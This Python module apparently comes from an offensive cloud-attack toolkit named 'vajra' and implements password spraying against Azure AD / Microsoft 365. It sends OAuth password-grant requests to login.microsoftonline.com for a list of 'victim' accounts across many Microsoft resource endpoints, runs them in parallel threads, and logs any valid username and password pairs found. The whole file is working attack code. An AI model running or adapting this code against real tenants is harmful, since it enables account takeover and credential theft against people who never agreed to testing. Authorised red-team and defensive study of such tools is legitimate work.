

import adal, requests
from sqlalchemy.sql.expression import false, true
from vajra import db
from sqlalchemy.sql import text
from vajra.models import AddedVictims, StealerConfig, sprayingConfig, sprayingLogs, sprayingResult, Allusers, AttackStatus
from concurrent.futures import ThreadPoolExecutor, as_completed
import concurrent, threading
from vajra.azure.attacks.functions import gateway


class sprayingAttack():
    def spray(uuid, password, endpoint, victim):
        #context = adal.AuthenticationContext('https://login.microsoftonline.com/common', api_version=None, proxies=None, verify_ssl=True)
        #context.acquire_token_with_username_password(endpoint, victim, password, '1b730954-1685-4b74-9bfd-dac224a7b894')

        session = requests.Session()
        session.mount("https://login.microsoftonline.com", gateway)
        
        url = 'https://login.microsoftonline.com/common/oauth2/token'

        # Define the data to be sent to the server
        data = {'grant_type': 'password','client_id': '1b730954-1685-4b74-9bfd-dac224a7b894','username': victim,'password': password,'resource': endpoint}

        response = session.post(url,  data=data)

        if response.status_code != 400:
            if response.status_code == 200:
                db.session.add(sprayingResult(uuid=uuid, victim=victim, password=password, errorCode="", message="", endpoint=endpoint))
                message = f"Spraying: <br><span style=\"color:#7FFFD4\">[+] {victim} : {password}</span>" 
                db.session.add(sprayingLogs(uuid=uuid, message=message))
                db.session.commit()
                #query = text("INSERT INTO spraying_logs (uuid, message) VALUES (:uuid, :msg)")
                
                return True
            
            error_response = response.json()
            error_code = error_response['error_codes'][0]
            error_description = error_response['error_description']
            message = error_description.split("\n")[0]
            errorLog = f"<span style=\"color:red\"><br><br>Username: {victim} <br>Password: {password} <br> Message: {message}<br></span>"
            db.session.add(sprayingLogs(uuid=uuid, message=errorLog))

            db.session.add(sprayingResult(uuid=uuid, victim=victim, password=password, errorCode=error_code, message=message, endpoint=endpoint))
            db.session.commit()

            return True


                
                
    def startAttack(uuid):
        #db.engine.execute(text("UPDATE attack_status SET spraying ='True' WHERE uuid = :uuid"), uuid=uuid)
        attack_status = AttackStatus.query.filter_by(uuid=uuid).first()
        attack_status.spraying = "True"
        db.session.commit()
        endpoints = [
            ["aad_graph_api", "https://graph.windows.net"],
            ["ms_graph_api", "https://graph.microsoft.com"],
            ["azure_mgmt_api", "https://management.azure.com"],
            ["windows_net_mgmt_api", "https://management.core.windows.net"],
            ["cloudwebappproxy", "https://proxy.cloudwebappproxy.net/registerapp"],
            ["officeapps", "https://officeapps.live.com"],
            ["outlook", "https://outlook.office365.com"],
            ["webshellsuite", "https://webshell.suite.office.com"],
            ["sara", "https://api.diagnostics.office.com"],
            ["office_mgmt", "https://manage.office.com"],
            ["msmamservice", "https://msmamservice.api.application"],
            ["spacesapi", "https://api.spaces.skype.com"],
            ["datacatalog", "https://datacatalog.azure.com"],
            ["database", "https://database.windows.net"],
            ["AzureKeyVault", "https://vault.azure.net"],
            ["onenote", "https://onenote.com"],
            ["o365_yammer", "https://api.yammer.com"],
            ["skype4business", "https://api.skypeforbusiness.com"],
            ["o365_exchange", "https://outlook-sdf.office.com"]
            ]
        
        victims = Allusers.query.filter_by(uuid=uuid).all()
        getconfig = sprayingConfig.query.filter_by(uuid=uuid).first()
        advanceSpray = getconfig.advanceSpray
        if getconfig.password != "":
            password = getconfig.password

        if getconfig.customVictims == "checked":
            victims = AddedVictims.query.filter_by(uuid=uuid).all()
            message = "<br><span style=\"color:#7FFFD4\">[+] Custom victim Enabled</span>"
            db.session.add(sprayingLogs(uuid=uuid, message=message))
            query = text("INSERT INTO spraying_logs (uuid, message) VALUES (:uuid, :msg)")
            db.engine.execute(query, uuid=uuid, msg=message)
            db.session.commit()

        processes = []
        with ThreadPoolExecutor(max_workers=10) as executor:
            for victim in victims:
                victim = victim.userPrincipalName
                db.session.query(sprayingResult).filter_by(uuid=uuid, victim=victim).delete()
                if "#EXT#" in victim:
                    continue
                if advanceSpray == "checked":
                    for endpoint in endpoints:
                        endpoint = endpoint[1]
                        message = f"<br><span style=\"color:yellow\">[!] {victim} : {endpoint}</span>"
                        db.session.add(sprayingLogs(uuid=uuid, message=message))
                        db.session.commit()
                        processes.append(executor.submit(sprayingAttack.spray, uuid, password, endpoint, victim))
                        

                if advanceSpray == "":
                    endpoint = endpoints[1][1]
                    message = f"<br><span style=\"color:yellow\">[!] {victim}</span>"
                    db.session.add(sprayingLogs(uuid=uuid, message=message))
                    db.session.commit()
                    #processes.append(executor.submit(sprayingAttack.spray, uuid, password, endpoint, victim))
                    threading.Thread(target=sprayingAttack.spray,args=(uuid, password, endpoint, victim)).start()

            for task in concurrent.futures.as_completed(processes):
                result = task.result()
                if result == True:
                    # If the spraying was successful, cancel all the remaining tasks
                    for remaining_future in processes:
                        if not remaining_future.done():
                            remaining_future.cancel()
                            executor.shutdown(wait=True)
                    break

#        db.engine.execute(text("UPDATE attack_status SET spraying ='False' WHERE uuid = :uuid"), uuid=uuid)
        attack_status = AttackStatus.query.filter_by(uuid=uuid).first()
        attack_status.spraying = "False"
        db.session.commit()